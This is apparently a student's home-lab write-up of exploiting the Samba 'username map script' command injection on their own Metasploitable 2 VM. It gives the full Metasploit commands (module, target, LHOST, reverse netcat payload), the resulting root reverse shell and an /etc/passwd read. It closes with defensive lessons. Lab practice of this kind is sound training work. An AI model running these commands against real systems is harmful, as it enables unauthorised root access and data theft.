# Writeup #3 — Exploitation: Samba Usermap Script Root Shell

**Date:** December 14, 2026

## Objective

Second exploitation exercise in the lab, right after the vsftpd backdoor (Writeup #2): use Metasploit from Kali to exploit the Samba `username map script` command injection on my own Metasploitable 2 target and get a root shell — this time a reverse shell back to Kali instead of a bind shell. All activity is against my own VMs on the isolated VirtualBox internal network (`labnet`), with no internet access for the target. The Nmap scan in Writeup #1 had already shown Samba 3.0.20-Debian running on the target, which pointed at this module.

## Tools

- **Kali Linux** (VirtualBox VM, originally from SAIT ITSC 320) — attacker machine, `192.168.56.100` on `labnet`
- **Metasploitable 2** (VirtualBox VM) — intentionally vulnerable target, `192.168.56.101` on `labnet`, internal network only
- **Metasploit Framework** (`msfconsole`)
  - Module: `exploit/multi/samba/usermap_script`
  - Payload: `cmd/unix/reverse_netcat`

## Commands & steps

### 1. Get out of the previous shell first

I was still sitting in the raw root shell from the vsftpd exploit, so typing the next Metasploit command just echoed back with no effect. Lesson from Writeup #2 again: know which shell you're in before typing.

![Still in the vsftpd shell, Samba command has no effect](../screenshots/14-shell-exit-samba-typed.png)

Ctrl+C and confirming the abort closed command shell session 1 and dropped me back at the `msfconsole` prompt. (Typing `msfconsole` there just errors — `msfconsole cannot be run inside msfconsole`.)

### 2. Load the Samba module and configure it

```
msf exploit(unix/ftp/vsftpd_234_backdoor) > use exploit/multi/samba/usermap_script
[*] No payload configured, defaulting to cmd/unix/reverse_netcat
msf exploit(multi/samba/usermap_script) > set RHOSTS 192.168.56.101
RHOSTS => 192.168.56.101
msf exploit(multi/samba/usermap_script) > set PAYLOAD cmd/unix/reverse_netcat
PAYLOAD => cmd/unix/reverse_netcat
msf exploit(multi/samba/usermap_script) > set LHOST 192.168.56.100
LHOST => 192.168.56.100
```

`RHOSTS` is the target; `LHOST` is my Kali address on `labnet`, because with a reverse payload the target connects back to me — so Metasploit needs to know where to listen.

![Samba usermap module configured: RHOSTS, PAYLOAD, LHOST](../screenshots/15-samba-module-configured.png)

### 3. Run — reverse shell

```
msf exploit(multi/samba/usermap_script) > run
[*] Started reverse TCP handler on 192.168.56.100:4444
[*] Command shell session 2 opened (192.168.56.100:4444 -> 192.168.56.101:45080) at 2026-12-14 19:04:19 -0700
```

One run, straight in. Metasploit started its reverse TCP handler on Kali port 4444, fired the exploit at Samba, and the target connected back — command shell session 2.

![Reverse shell session 2 opened from Metasploitable](../screenshots/16-samba-reverse-shell-opened.png)

### 4. Verify the shell

One command per line this time:

```
whoami
root
id
uid=0(root) gid=0(root)
hostname
metasploitable
cat /etc/passwd | head
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/bin/sh
bin:x:2:2:bin:/bin:/bin/sh
sys:x:3:3:sys:/dev:/bin/sh
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/bin/sh
man:x:6:12:man:/var/cache/man:/bin/sh
lp:x:7:7:lp:/var/spool/lpd:/bin/sh
mail:x:8:8:mail:/var/mail:/bin/sh
news:x:9:9:news:/var/spool/news:/bin/sh
```

Confirmed: root again (`uid=0`), and this time I could read files off the target — `/etc/passwd` shows the system accounts, starting with root.

![whoami root, id uid=0, /etc/passwd read from target](../screenshots/17-samba-root-whoami-passwd.png)

## Key takeaway

Two different services, same result: unauthenticated root. The Samba username map script flaw is a command injection — a crafted username gets passed to a shell script on the server, so the attacker's input runs as commands, and since Samba runs as root, the shell that comes back is root. Comparing the two exploits taught me the bind vs reverse distinction hands-on: vsftpd opened a listener on the target (port 6200) that I connected to, while Samba made the target connect back to a handler on Kali (port 4444) — which is why `LHOST` mattered here and didn't before. From the defender's side, both writeups make the same point: an old, unpatched service facing the network is a full compromise waiting to happen, and outbound connections from a server to an unknown host on a random port are exactly the kind of thing detection should catch — which is the next phase of this lab.
